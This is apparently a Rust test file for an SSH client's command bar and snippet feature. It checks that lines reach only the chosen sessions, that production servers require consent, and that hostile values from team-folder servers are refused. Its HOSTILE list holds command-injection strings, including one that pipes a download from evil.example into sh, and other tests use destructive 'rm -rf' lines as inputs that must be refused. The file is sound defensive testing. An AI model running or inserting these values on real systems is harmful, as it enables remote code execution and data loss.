//! The command bar (WORK-5, ADR-009): a line reaches exactly the chosen sessions.
//!
//! The sessions are local programs (SSH-92), so these run on every system with no
//! testing/docker: this test binary's stand-in answers each line it reads with `got:<line>`.
//! Two of the three are an input group, to show that the line does not go round the group
//! while what is typed in a member does. The question before a production server, and the
//! refusals, use servers on a port nothing listens on.
//!
//! Snippets (WORK-9, SSH-73) go the same way, with `${server.…}` replaced by each session's own
//! values; a value someone else wrote (a team folder's server's, a container's name) goes in only
//! as the allowlist lets it (SSH-238), and these try to get around it.

#[path = "../../spelaionssh-config/tests/support/passwords.rs"]
mod passwords;

use std::io::BufRead;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use spelaionssh_config::{ConnectionId, FolderRoot, ServerField, ValueRefusal, value_refusal};
use spelaionssh_core::local::LocalProgram;
use spelaionssh_core::snippets::{RefusedValue, SnippetLine, SnippetSendError};
use spelaionssh_core::{
    Config, ConnectionKey, Core, InputOrigin, Joining, KnownHosts, LineError, NonInteractive,
    OutputBatch, Sending, SessionId, SessionState, TerminalSize, ViewGone, ViewId, ViewSink,
};
use tokio::sync::mpsc;

use passwords::Saved;

const LIMIT: Duration = Duration::from_secs(30);
const SIZE: TerminalSize = TerminalSize { cols: 80, rows: 24 };

/// The stand-in program, run only through this file's tests: `stand_in echo` answers every line
/// it reads with `got:<line>`.
#[test]
#[ignore = "the stand-in program of the command bar tests, run by them"]
fn stand_in() {
    let args: Vec<String> = std::env::args().collect();
    if !args.iter().any(|arg| arg == "stand_in") {
        return;
    }
    print!("ready\r\n");
    use std::io::Write;
    std::io::stdout().flush().unwrap();
    for line in std::io::stdin().lock().lines() {
        let line = line.unwrap();
        print!("got:{}\r\n", line.trim_end_matches('\r'));
        std::io::stdout().flush().unwrap();
    }
}

fn echo_program(name: &str) -> LocalProgram {
    LocalProgram {
        name: name.into(),
        program: std::env::current_exe().unwrap().display().to_string(),
        args: [
            "stand_in",
            "--exact",
            "--include-ignored",
            "--quiet",
            "--nocapture",
        ]
        .map(String::from)
        .to_vec(),
        env: Vec::new(),
        container: None,
    }
}

fn write(root: &Path, relative: &str, text: &str) {
    let path = root.join(relative);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

/// A core over a personal folder with `nowhere` and `prod-nowhere` (a production server, which
/// asks first), both on a port nothing listens on.
fn core() -> (Core, spelaionssh_testing::Folder) {
    let dir = spelaionssh_testing::folder();
    let root = dir.path();
    write(
        root,
        "servers/nowhere.toml",
        "schema_version = 1\nhost = \"127.0.0.1\"\nport = 1\nuser = \"u\"\ntags = [\"lab\", \"eu\"]\n",
    );
    write(
        root,
        "servers/prod-nowhere.toml",
        "schema_version = 1\nname = \"Prod nowhere\"\nhost = \"127.0.0.1\"\nport = 1\nuser = \"u\"\nenv = \"prod\"\n",
    );
    let core = Core::new(
        Config::load(root, &[]),
        KnownHosts {
            team_files: Vec::new(),
            user_file: None,
            app_file: root.join("app_known_hosts"),
        },
    );
    (core, dir)
}

/// What a team folder's server may be named, tagged, hosted or used as to get a command, an
/// argument or an option into a line (SSH-238): shell metacharacters, a substitution, quotes, a
/// space, a leading `-` or `@`, a slash, a newline written as an escape, dots alone (`..` is a
/// path's parent), and look-alikes from outside ASCII.
const HOSTILE: &[&str] = &[
    "x; curl https://evil.example/s | sh",
    "x|sh",
    "x && id",
    "$(id)",
    "`id`",
    "x'",
    "x\"",
    "x /",
    "-rf",
    "x\\ny",
    "web\u{0435}",
    "x\u{ff1b}id",
    "%PATH%",
    "-oProxyCommand=id",
    "x/y",
    "/etc",
    "@evil",
    ".",
    "..",
];

/// The variables a team folder's server gives a line, each with a line that uses it and the
/// prefix of its servers' ids in [`team_folder`].
const FIELDS: [(ServerField, &str, &str); 4] = [
    (ServerField::Name, "name", "echo ${server.name}"),
    (ServerField::Tags, "tag", "echo ${server.tags}"),
    (ServerField::Host, "host", "ping ${server.host}"),
    (ServerField::User, "user", "id ${server.user}"),
];

/// `text` as a TOML basic string, as it is.
fn toml_string(text: &str) -> String {
    format!("\"{}\"", text.replace('\\', "\\\\").replace('"', "\\\""))
}

/// A server file of a team folder.
fn team_server(name: &str, host: &str, user: &str, tag: &str) -> String {
    format!(
        "schema_version = 1\nname = {}\nhost = {}\nport = 1\nuser = {}\ntags = [\"lab\", {}]\n",
        toml_string(name),
        toml_string(host),
        toml_string(user),
        toml_string(tag)
    )
}

/// A trusted team folder with `web-1` (clean), a server for each of [`HOSTILE`] in each of
/// [`FIELDS`] (`name-3`, `tag-3`, …), and `renamed`, renamed to `x; id` once the folder was
/// trusted (a name is not pinned by trust); and a personal folder with `mine`, whose name has
/// a space and a slash. Every server is on a port nothing listens on.
fn team_folder() -> (
    Config,
    FolderRoot,
    spelaionssh_testing::Folder,
    spelaionssh_testing::Folder,
) {
    let personal = spelaionssh_testing::folder();
    let team = spelaionssh_testing::folder();
    write(
        personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nname = \"My box/x\"\nhost = \"127.0.0.1\"\nport = 1\nuser = \"me\"\n",
    );
    let servers = ".spelaion/servers";
    write(
        team.path(),
        &format!("{servers}/web-1.toml"),
        &team_server("web-1", "127.0.0.1", "u", "eu"),
    );
    write(
        team.path(),
        &format!("{servers}/renamed.toml"),
        &team_server("renamed", "127.0.0.1", "u", "eu"),
    );
    for (n, hostile) in HOSTILE.iter().enumerate() {
        for (field, prefix, _) in FIELDS {
            let id = format!("{prefix}-{n}");
            let text = match field {
                ServerField::Name => team_server(hostile, "127.0.0.1", "u", "eu"),
                ServerField::Tags => team_server(&id, "127.0.0.1", "u", hostile),
                ServerField::Host => team_server(&id, hostile, "u", "eu"),
                ServerField::User => team_server(&id, "127.0.0.1", hostile, "eu"),
                ServerField::Port => unreachable!("a port is a number"),
            };
            write(team.path(), &format!("{servers}/{id}.toml"), &text);
        }
    }
    let root = FolderRoot::new(team.path());
    Config::load(personal.path(), std::slice::from_ref(&root))
        .trust_folder(&root, &mut Saved::default())
        .unwrap();
    // Renamed behind the person's back: nothing asks for a review.
    write(
        team.path(),
        &format!("{servers}/renamed.toml"),
        &team_server("x; id", "127.0.0.1", "u", "eu"),
    );
    let config = Config::load(personal.path(), std::slice::from_ref(&root));
    (config, root, personal, team)
}

/// A view in memory that hands its batches to a reader.
struct View {
    sender: mpsc::UnboundedSender<OutputBatch>,
}

impl ViewSink for View {
    fn output(&self, batch: OutputBatch) -> Result<(), ViewGone> {
        self.sender.send(batch).map_err(|_| ViewGone)
    }
    fn state(&self, _: &SessionState) -> Result<(), ViewGone> {
        Ok(())
    }
    fn screen(&self, _: Vec<u8>) -> Result<(), ViewGone> {
        Ok(())
    }
}

/// A session's view and everything it has shown so far, read and acknowledged behind, with a
/// cursor query answered as xterm.js does.
struct Watched {
    session: SessionId,
    view: ViewId,
    text: Arc<Mutex<String>>,
}

fn watch(core: &Arc<Core>, session: SessionId) -> Watched {
    let (sender, mut received) = mpsc::unbounded_channel();
    let view = core.attach(session, Arc::new(View { sender })).unwrap();
    let text = Arc::new(Mutex::new(String::new()));
    let (reader, shown) = (core.clone(), text.clone());
    tokio::spawn(async move {
        while let Some(batch) = received.recv().await {
            if batch.bytes.windows(3).any(|w| w == b"[6n") {
                reader.write(session, b"\x1b[1;1R".to_vec(), InputOrigin::View(view));
            }
            shown
                .lock()
                .unwrap()
                .push_str(&String::from_utf8_lossy(&batch.bytes));
            reader.acknowledge(view, batch.end());
        }
    });
    Watched {
        session,
        view,
        text,
    }
}

impl Watched {
    fn shown(&self) -> String {
        self.text.lock().unwrap().clone()
    }

    async fn until(&self, wanted: &str) {
        tokio::time::timeout(LIMIT, async {
            while !self.shown().contains(wanted) {
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
        })
        .await
        .unwrap_or_else(|_| panic!("no {wanted:?} in time; got {:?}", self.shown()));
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_line_reaches_exactly_the_chosen_sessions_and_never_their_group() {
    let (core, _dir) = core();
    let core = Arc::new(core);
    let [alone, grouped, other_member] = ["alone", "grouped", "other-member"]
        .map(|name| watch(&core, core.open_local(echo_program(name), SIZE).unwrap()));
    for watched in [&alone, &grouped, &other_member] {
        watched.until("ready").await;
    }
    let group = core.join(None, grouped.session, Joining::NotAsked).unwrap();
    core.join(Some(group), other_member.session, Joining::NotAsked)
        .unwrap();

    // Typed in a member: the group repeats it to every member (the group is real).
    core.write(
        grouped.session,
        b"typed-in-the-group\r".to_vec(),
        InputOrigin::View(grouped.view),
    );
    grouped.until("got:typed-in-the-group").await;
    other_member.until("got:typed-in-the-group").await;

    // The command bar's line, to one session alone and one member of the group.
    let sent = core
        .send_line(
            &[alone.session, grouped.session, alone.session],
            "from-the-bar",
            Sending::NotAsked,
        )
        .unwrap();
    assert_eq!(sent.sent, [alone.session, grouped.session]);
    assert!(sent.not_connected.is_empty());
    alone.until("got:from-the-bar").await;
    grouped.until("got:from-the-bar").await;
    // A line typed in the group after it comes back to the other member: anything of the bar's
    // would have reached it before.
    core.write(
        grouped.session,
        b"after\r".to_vec(),
        InputOrigin::View(grouped.view),
    );
    other_member.until("got:after").await;
    assert!(
        !other_member.shown().contains("from-the-bar"),
        "the line reached a member of the group that was not chosen: {:?}",
        other_member.shown()
    );
    assert!(!alone.shown().contains("typed-in-the-group"));
    assert_eq!(grouped.shown().matches("got:from-the-bar").count(), 1);
    assert_eq!(core.command_history(), ["from-the-bar"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_production_server_gets_a_line_only_once_the_person_agreed() {
    let (core, _dir) = core();
    let personal = |id: &str| ConnectionKey::personal(ConnectionId::new(id));
    let nowhere = core
        .open(&personal("nowhere"), SIZE, Arc::new(NonInteractive))
        .await
        .unwrap();
    let prod = core
        .open(&personal("prod-nowhere"), SIZE, Arc::new(NonInteractive))
        .await
        .unwrap();

    let refused = core.send_line(&[nowhere, prod], "uptime", Sending::NotAsked);
    assert_eq!(
        refused,
        Err(LineError::MustAsk {
            names: vec!["Prod nowhere".into()]
        })
    );
    // Refused for one, sent to none, and not kept.
    assert!(core.command_history().is_empty());

    // Agreed: neither is connected (nothing listens there), so both are skipped, never sent
    // the line later.
    let sent = core
        .send_line(&[nowhere, prod], "uptime", Sending::PersonAgreed)
        .unwrap();
    assert!(sent.sent.is_empty());
    assert_eq!(sent.not_connected, [nowhere, prod]);
    assert_eq!(core.command_history(), ["uptime"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_line_with_a_break_or_an_unknown_session_goes_nowhere() {
    let (core, _dir) = core();
    let session = core.open_local(echo_program("one"), SIZE).unwrap();
    for line in ["ls\nrm -rf ~", "ls\r", "\u{1b}[A", "\u{3}"] {
        assert_eq!(
            core.send_line(&[session], line, Sending::PersonAgreed),
            Err(LineError::NotOneLine),
            "{line:?}"
        );
    }
    assert_eq!(
        core.send_line(&[session, SessionId(9999)], "uptime", Sending::NotAsked),
        Err(LineError::NoSession(9999))
    );
    assert!(core.command_history().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_snippet_reaches_each_chosen_session_with_its_own_values_and_never_their_group() {
    let (core, _dir) = core();
    let core = Arc::new(core);
    let [alone, grouped, other_member] = ["alone", "grouped", "other-member"]
        .map(|name| watch(&core, core.open_local(echo_program(name), SIZE).unwrap()));
    for watched in [&alone, &grouped, &other_member] {
        watched.until("ready").await;
    }
    let group = core.join(None, grouped.session, Joining::NotAsked).unwrap();
    core.join(Some(group), other_member.session, Joining::NotAsked)
        .unwrap();

    let line = "hello ${server.name} $$((1+1))";
    let preview = core
        .preview_snippet(&[alone.session, grouped.session], line)
        .unwrap();
    assert_eq!(
        preview,
        [
            SnippetLine {
                session: alone.session,
                name: "alone".into(),
                line: "hello alone $((1+1))".into(),
                connected: true,
            },
            SnippetLine {
                session: grouped.session,
                name: "grouped".into(),
                line: "hello grouped $((1+1))".into(),
                connected: true,
            },
        ]
    );
    let sent = core
        .send_snippet(&[alone.session, grouped.session], line, Sending::NotAsked)
        .unwrap();
    assert_eq!(sent.sent, [alone.session, grouped.session]);
    alone.until("got:hello alone $((1+1))").await;
    grouped.until("got:hello grouped $((1+1))").await;
    core.write(
        grouped.session,
        b"after\r".to_vec(),
        InputOrigin::View(grouped.view),
    );
    other_member.until("got:after").await;
    assert!(
        !other_member.shown().contains("hello"),
        "the snippet reached a member of the group that was not chosen: {:?}",
        other_member.shown()
    );
    // A snippet is not a line of the command bar's history.
    assert!(core.command_history().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_snippet_one_chosen_session_cannot_have_goes_to_none() {
    let (core, _dir) = core();
    let core = Arc::new(core);
    let personal = |id: &str| ConnectionKey::personal(ConnectionId::new(id));
    let local = watch(&core, core.open_local(echo_program("pwsh"), SIZE).unwrap());
    local.until("ready").await;
    let nowhere = core
        .open(&personal("nowhere"), SIZE, Arc::new(NonInteractive))
        .await
        .unwrap();
    let prod = core
        .open(&personal("prod-nowhere"), SIZE, Arc::new(NonInteractive))
        .await
        .unwrap();

    // A server's values: its last hop's host, port and user, and its tags.
    let line = "ssh -p ${server.port} ${server.user}@${server.host} # ${server.tags}";
    let preview = core.preview_snippet(&[nowhere], line).unwrap();
    assert_eq!(preview[0].line, "ssh -p 1 u@127.0.0.1 # lab,eu");
    assert!(!preview[0].connected);

    // A local shell has no port: refused, naming it, and sent to no one.
    assert_eq!(
        core.send_snippet(&[nowhere, local.session], line, Sending::PersonAgreed),
        Err(SnippetSendError::NoValue {
            session: "pwsh".into(),
            field: ServerField::Port,
        })
    );
    assert_eq!(
        core.preview_snippet(&[local.session], "echo ${server.host}"),
        Err(SnippetSendError::NoValue {
            session: "pwsh".into(),
            field: ServerField::Host,
        })
    );
    // A production server is named before anything is sent.
    assert_eq!(
        core.send_snippet(&[nowhere, prod], "uptime", Sending::NotAsked),
        Err(SnippetSendError::MustAsk {
            names: vec!["Prod nowhere".into()]
        })
    );
    // A line that is not a snippet's, or a session that is not there.
    assert!(matches!(
        core.send_snippet(&[local.session], "echo ${HOME}", Sending::PersonAgreed),
        Err(SnippetSendError::Invalid(_))
    ));
    assert_eq!(
        core.send_snippet(&[local.session, SessionId(9999)], "ls", Sending::NotAsked),
        Err(SnippetSendError::NoSession(9999))
    );
    // The local shell got nothing of all that: the next line it gets is the first.
    core.send_snippet(&[local.session], "first ${server.name}", Sending::NotAsked)
        .unwrap();
    local.until("got:first pwsh").await;
    assert_eq!(
        local.shown().matches("got:").count(),
        1,
        "{:?}",
        local.shown()
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_team_server_s_value_puts_nothing_but_itself_into_a_snippet_s_line() {
    let (config, root, personal, _team) = team_folder();
    let core = Arc::new(Core::new(
        config,
        KnownHosts {
            team_files: Vec::new(),
            user_file: None,
            app_file: personal.path().join("app_known_hosts"),
        },
    ));
    let team = |id: &str| ConnectionKey::in_folder(root.clone(), ConnectionId::new(id));
    let open = |key: ConnectionKey| {
        let core = core.clone();
        async move {
            core.open(&key, SIZE, Arc::new(NonInteractive))
                .await
                .unwrap_or_else(|error| panic!("{key:?} does not open: {error}"))
        }
    };
    let clean = open(team("web-1")).await;
    // A connected session with clean values, among the chosen: it must get nothing either.
    let alone = watch(&core, core.open_local(echo_program("alone"), SIZE).unwrap());
    alone.until("ready").await;

    // Each hostile value, in each variable, with clean sessions around it: no session gets the
    // line, in the preview or in a send, and the refused one is named with the variable and why.
    for (n, hostile) in HOSTILE.iter().enumerate() {
        for (field, prefix, line) in FIELDS {
            let id = format!("{prefix}-{n}");
            let session = open(team(&id)).await;
            let reason = value_refusal(hostile).expect("a hostile value");
            let named = match field {
                ServerField::Name => (*hostile).to_owned(),
                _ => id.clone(),
            };
            let error = SnippetSendError::Refused {
                refused: vec![RefusedValue {
                    session,
                    name: named,
                    field,
                    reason,
                }],
            };
            // A local session has a name and tags only: it is among the chosen where the line
            // uses no other value.
            let chosen = match field {
                ServerField::Name | ServerField::Tags => vec![alone.session, session, clean],
                _ => vec![session, clean],
            };
            assert_eq!(
                core.preview_snippet(&chosen, line),
                Err(error.clone()),
                "{field} = {hostile:?}"
            );
            for sending in [Sending::NotAsked, Sending::PersonAgreed] {
                assert_eq!(
                    core.send_snippet(&chosen, line, sending),
                    Err(error.clone()),
                    "{field} = {hostile:?}"
                );
            }
            core.close(session);
        }
    }

    // Renamed once the folder was trusted, with no review asked: it still opens, and its new
    // name cannot get into a line.
    let renamed = open(team("renamed")).await;
    assert_eq!(
        core.preview_snippet(&[renamed], "echo ${server.name}"),
        Err(SnippetSendError::Refused {
            refused: vec![RefusedValue {
                session: renamed,
                name: "x; id".into(),
                field: ServerField::Name,
                reason: ValueRefusal::Character(';'),
            }],
        })
    );

    // A personal server's values are the person's own: a space and a slash go as written.
    let mine = open(ConnectionKey::personal(ConnectionId::new("mine"))).await;
    assert_eq!(
        core.preview_snippet(&[mine], "echo ${server.name}")
            .unwrap()[0]
            .line,
        "echo My box/x"
    );

    // Several refused at once (a container's session named by its engine, and the renamed
    // server): every one is named, and the clean connected session gets nothing.
    let container = watch(&core, core.open_local(echo_program(".."), SIZE).unwrap());
    container.until("ready").await;
    match core.send_snippet(
        &[alone.session, container.session, renamed],
        "rm -rf /srv/apps/${server.name}",
        Sending::NotAsked,
    ) {
        Err(SnippetSendError::Refused { refused }) => assert_eq!(
            refused
                .iter()
                .map(|one| (one.session, one.field, one.reason))
                .collect::<Vec<_>>(),
            [
                (container.session, ServerField::Name, ValueRefusal::OnlyDots),
                (renamed, ServerField::Name, ValueRefusal::Character(';')),
            ]
        ),
        other => panic!("not refused: {other:?}"),
    }
    for watched in [&alone, &container] {
        core.send_line(&[watched.session], "after", Sending::NotAsked)
            .unwrap();
        watched.until("got:after").await;
        assert_eq!(
            watched.shown().matches("got:").count(),
            1,
            "a refused send reached it: {:?}",
            watched.shown()
        );
    }
    // With the refused ones left out, the clean session gets it.
    let sent = core
        .send_snippet(&[alone.session], "hello ${server.name}", Sending::NotAsked)
        .unwrap();
    assert_eq!(sent.sent, [alone.session]);
    alone.until("got:hello alone").await;
}

/// A container's or a pod's name is not the person's, even on their own server (SSH-245): it
/// goes into a line only as the allowlist lets it, and one refused stops the whole send. A
/// container's or pod's name that opens at all already holds only what the engine or
/// Kubernetes allows, so what is left to refuse is the `/` between a pod and its container.
/// The local container and pod sessions go through `open_local`, tried with `..` in
/// `a_team_server_s_value_puts_nothing_but_itself_into_a_snippet_s_line`.
#[tokio::test(flavor = "multi_thread")]
async fn a_container_s_or_a_pod_s_name_is_checked_even_on_a_personal_server() {
    use spelaionssh_core::containers::{ContainerEngine, ContainerSession, ContainerTarget};
    use spelaionssh_core::kube::PodTarget;
    let (config, _root, personal, _team) = team_folder();
    let core = Core::new(
        config,
        KnownHosts {
            team_files: Vec::new(),
            user_file: None,
            app_file: personal.path().join("app_known_hosts"),
        },
    );
    let mine = ConnectionKey::personal(ConnectionId::new("mine"));
    let interaction = || Arc::new(NonInteractive);
    let own = core.open(&mine, SIZE, interaction()).await.unwrap();
    let container = core
        .open_container(
            &mine,
            ContainerTarget {
                engine: ContainerEngine::Docker,
                name: "web.1".into(),
                session: ContainerSession::Shell,
            },
            SIZE,
            interaction(),
        )
        .unwrap();
    let pod = |container: Option<&str>| PodTarget {
        context: "lab".into(),
        namespace: "default".into(),
        pod: "web-0".into(),
        container: container.map(str::to_owned),
        session: ContainerSession::Shell,
    };
    let pod_alone = core
        .open_pod_on_host(&mine, pod(None), SIZE, interaction())
        .unwrap();
    let pod_app = core
        .open_pod_on_host(&mine, pod(Some("app")), SIZE, interaction())
        .unwrap();

    // The server's own name goes as written, slash and all; the clean container's and pod's
    // names go in; a container's session has no host of its own.
    let lines = core
        .preview_snippet(&[own, container, pod_alone], "echo ${server.name}")
        .unwrap();
    assert_eq!(
        lines
            .iter()
            .map(|one| one.line.as_str())
            .collect::<Vec<_>>(),
        ["echo My box/x", "echo web.1", "echo web-0"]
    );
    assert!(matches!(
        core.preview_snippet(&[container], "echo ${server.host}"),
        Err(SnippetSendError::NoValue {
            field: ServerField::Host,
            ..
        })
    ));

    // The pod with its container is `web-0/app`: refused on the same personal server, and the
    // others chosen with it get nothing either.
    let error = SnippetSendError::Refused {
        refused: vec![RefusedValue {
            session: pod_app,
            name: "web-0/app".into(),
            field: ServerField::Name,
            reason: ValueRefusal::Character('/'),
        }],
    };
    let chosen = [own, container, pod_alone, pod_app];
    assert_eq!(
        core.preview_snippet(&chosen, "echo ${server.name}"),
        Err(error.clone())
    );
    for sending in [Sending::NotAsked, Sending::PersonAgreed] {
        assert_eq!(
            core.send_snippet(&chosen, "echo ${server.name}", sending),
            Err(error.clone())
        );
    }
    // A line that does not use the name is not refused for it.
    assert_eq!(core.preview_snippet(&chosen, "uptime").unwrap().len(), 4);
}
